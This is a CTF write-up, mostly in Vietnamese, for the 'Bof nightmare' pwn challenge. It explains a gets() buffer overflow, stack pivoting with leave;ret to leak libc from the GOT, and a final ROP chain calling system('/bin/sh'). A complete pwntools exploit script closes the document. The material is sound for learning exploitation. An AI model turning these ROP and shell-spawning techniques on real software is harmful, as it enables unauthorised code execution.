# Bof nightmare
## Source code:
```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  setvbuf(stdin, 0, 2, 0);
  setvbuf(_bss_start, 0, 2, 0);
  puts("================================");
  puts("        Welcome to KCSC");
  puts("     miniCTF 2026 - NIGHTMARE");
  puts("================================");
  challenge();
  return 0;
}
int challenge()
{
  char v1[48]; // [rsp+0h] [rbp-30h] BYREF

  puts("[ KCSC miniCTF - NIGHTMARE ]");
  puts("Congratulations! You defeated the warmup. Now, welcome to the nightmare.");
  printf("> ");
  gets(v1);
  printf("\nYou entered: %s\n", v1);
  return puts("Nice try... but this is only the beginning. The nightmare is still waiting for you!");
}
```
## Bug
Bài này một dạng buffer overflow nâng cao.Ta có thể thấy rất rõ bug tại gets cho phép ta nhập vào vô hạn byte.Kèm với đó là bài chẳng cho dữ kiện gì nữa mục đích là yêu cầu ta dùng các gadget cho sẵn của bài và tận dụng lun những lệnh asm trong bài để control và getshell.Đương nhiên là gadget không có quá nhiều và có sẵn những gadget quan trọng như pop rdi cho ta đâu
<img width="1233" height="1429" alt="image" src="https://github.com/user-attachments/assets/5225c82b-f4b6-4362-8d48-281d41b71bd3" />
## How to solve
Hướng giải vẫn sẽ là tìm cách leak libc rồi dùng gadget tạo thành ropchain rồi nhảy vào đó
- Đầu tiên nhìn vào gadget có sẵn thì thấy chả có cái nào công dụng cả vì ta cần phải control được rax rồi mới tận dụng `mov rdi,rax` có sẵn trong bài.Nhưng mà trong đống đó chả có cái nào mov rax hay mov eax hay pop rax
<img width="1253" height="844" alt="image" src="https://github.com/user-attachments/assets/83b01c93-f2bc-4e49-9c43-490c34d2cf3b" />

 Tuy nhiên nếu để ý thì ta sẽ thấy rằng trong code của bài thì nó sẽ `lea rax,[rbp-0x30]` rồi sau đó mới `move rdi,rax` để làm tham số vậy là nếu ta có thể control được rbp thì ta sẽ kiểm soát được rdi rồi
 
<img width="414" height="98" alt="image" src="https://github.com/user-attachments/assets/83de4a68-733e-4d1b-83b9-af0b38e44d0c" />

- Giờ đầu tiên ta cần phải leak libc và bài này thì cơ chế bảo mật của nó như sau:
<img width="1243" height="321" alt="image" src="https://github.com/user-attachments/assets/a4c5cd66-6f47-4daf-8c48-a3f008e57ecd" />

Vậy thì ta chỉ cần mở bảng got ra rồi chọn đại một cái để leak là xong.Nói là chọn đại thôi nhưng cũng cần phải chọn sao cho phù hợp để tránh đè nhầm lên got khác dẫn tới lỗi và mình chọn 
<img width="1253" height="64" alt="image" src="https://github.com/user-attachments/assets/99a1767c-db0f-4c4f-8eff-9ffdb20143c3" />

Mình chọn nó là bởi vì nó là cái chứa địa chỉ libc cuối cùng rồi nên sẽ không vô đình đè nhầm lên got nào nữa và thứ 2 là bởi vì đằng sau nó là một khoảng trống cực kì là lớn mình có thể tận dụng khoảng đó để set up payload của mình mà không sợ ghi nhầm vào vùng không có quyền hoặc đè bậy bạ lên một chỗ nào đó
<img width="1271" height="1524" alt="image" src="https://github.com/user-attachments/assets/d3d8cc77-012e-4bbb-aefd-172cd093d84e" />

Giờ mình chỉ cần thay saved rbp thành 0x404070 rồi nhảy vào chỗ lệnh này để nó set up saved rbp thành rdi rồi in ra là leak được rồi

<img width="861" height="199" alt="image" src="https://github.com/user-attachments/assets/04b5e813-7a3f-4e01-b377-ecc5cd131b8b" />

Tuy nhiên có một vấn đề là leak nó xong thì chương trình phải được chạy tiếp để mình còn nhập ropchain rồi nhảy vào đó chứ.Tuy nhiên ở đây vì chưa nhập gì vào cả nên khi leak xong nó sẽ ret vào null tại vị trí 0x404070 và dead
- Vậy nên ở chỗ này trước khi leak libc ta phải nhập dữ liệu cho hướng đi tiếp theo sau khi leak libc rồi mà để nhập vào 0x404070 thì ta phải set up saved rbp thành 0x4040a0 để cho nó trừ rbp xuống rồi nhập vào đấy
<img width="827" height="42" alt="image" src="https://github.com/user-attachments/assets/b573bcd1-ab83-4824-af89-5fe4db9211e3" />

<img width="1138" height="462" alt="image" src="https://github.com/user-attachments/assets/fd6a18c8-26f4-43e8-aacb-0ddf029a9766" />

Giờ dữ liệu nhập vào sẽ bắt đầu từ 0x404070 nghĩa là cái khúc sau khi đã leak libc rồi mới nhảy vô đó nên mình cứ từ từ và tạm thời nhập padding vào đó rồi nhập đến ô rbp hiện tại
- Ta có sau khi leave thì giá trị tại rbp hiện tại sẽ thành rbp mới còn `rsp=rbp cũ+ 8`.Ví dụ:
    - Trước khi leave:
<img width="929" height="68" alt="image" src="https://github.com/user-attachments/assets/1e3edae0-be5c-4985-80fb-4ce33cce285c" />

    - Sau khi leave:
<img width="1057" height="80" alt="image" src="https://github.com/user-attachments/assets/0599b3fd-0e12-49d0-9fd0-9e0636c1d192" />

- Thì đó chính là cơ chế hoạt động nên ta nhập padding đến rbp hiện tại là 0x4040a0 rồi cho giá trị tại đó thành 0x404070 để nó sẽ làm rbp tiếp theo và nhập thêm 8 byte tiếp để làm saved rip
- Nghĩa là đầu tiên nó sẽ nhảy vô hàm nhập để ta nhập dữ liệu vào rồi sau đó nó sẽ nhảy vào chỗ leak để leak libc dựa trên những gì ta đã thiết lập tuy nhiên nếu để ý thì ta thấy rsp lúc này sẽ cực kì sát với vùng chỉ cho phép đọc mà thực thi hàm sẽ trừ rất nhiều rsp xuống nên nếu rsp thấp mà nó trừ xuống là sẽ bị lỗi ngay 
<img width="1263" height="87" alt="image" src="https://github.com/user-attachments/assets/e43a753a-31b5-4b04-9705-225788b42304" />

Khúc này thậm chí nó còn trừ tận 0x500 byte.Nên thay vì leak libc vội thì mình cho nó leave ret để đổi ngược rbp xuống rsp cho nó bự để khỏi lỗi và tại chỗ đó mình mới set up cho nó leak.
- Lúc này rsp đã đủ lớn rồi nên nó sẽ không còn lỗi nữa
<img width="583" height="76" alt="image" src="https://github.com/user-attachments/assets/7d1fa6ae-280d-474d-b8fe-73cef510405b" />

Vậy là đã có thể leak libc thành công.Giờ công việc tiếp theo là nhập ropchain vào thì ta phải nhảy vào gets.Tuy nhiên sau khi leak ra nó sẽ leave mà leave xong rsp nó lại thấp nên ta buộc phải set up thêm một lần leave ret nữa để cho nó cao lên lại 
- Khi nhập ropchain vào thì tiện tay set up sao cho saved rip vừa khít là pop rdi luôn để nó nhảy vào đó thực thi luôn mà không cần phải tốn thêm bước set up để nó nhảy vào đó thực thi là xong
<img width="1264" height="1472" alt="image" src="https://github.com/user-attachments/assets/c7e045d6-420b-4582-9439-6358e5708418" />

Thế là đã có flag rồi
## Solution
```c
#!/usr/bin/python3
from pwn import *

context.binary = exe = ELF('./nightmare_patched', checksec=False)
libc = ELF('./libc.so.6', checksec=False) 
context.terminal = ["cmd.exe", "/c", "start", "wt.exe", "wsl.exe", "bash", "-c"]

def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript = '''

        c
        ''')

s  = lambda data               : p.send(data)
sl = lambda data               : p.sendline(data)
sa = lambda msg, data          : p.sendafter(msg, data)
sla= lambda msg, data          : p.sendlineafter(msg, data)
r  = lambda nbytes=4096        : p.recv(nbytes)
ru = lambda msg, drop=True     : p.recvuntil(msg, drop=drop)
rl = lambda                    : p.recvline()
ia = lambda                    : p.interactive()

if args.REMOTE:
    p = remote('127.0.0.1', 1337)
else:
    p = process(exe.path)
# GDB()
input()
leaveret=0x000000000040120b
targetrbp=0x404070
sla(b'> ',b'a'*48+p64(targetrbp+0x30)+p64(0x4011d4))
sl(p64(0x404a40)+p64(leaveret)+b'a'*0x20+p64(0x404a00)+p64(leaveret)+b'a'*0x950+p64(targetrbp)+p64(0x4011e0)+b'c'*0x30+p64(0x404a80)+p64(0x4011d4))
ru(b'You entered: ')
ru(b'You entered: ')
ru(b'You entered: ')
libc_leak=u64(r(6)+b'\0'*2)
print('libc leak:',hex(libc_leak))
libc.address=libc_leak-0x2038e0
print('libc base:',hex(libc.address))
poprdi=libc.address+0x000000000010c08d
binsh=next(libc.search(b'/bin/sh'))
system=libc.sym['system']
ret=0x000000000040101a
payload=p64(poprdi)+p64(binsh)+p64(ret)+p64(system)
sl(b'a'*0x38+payload)
ia()
```
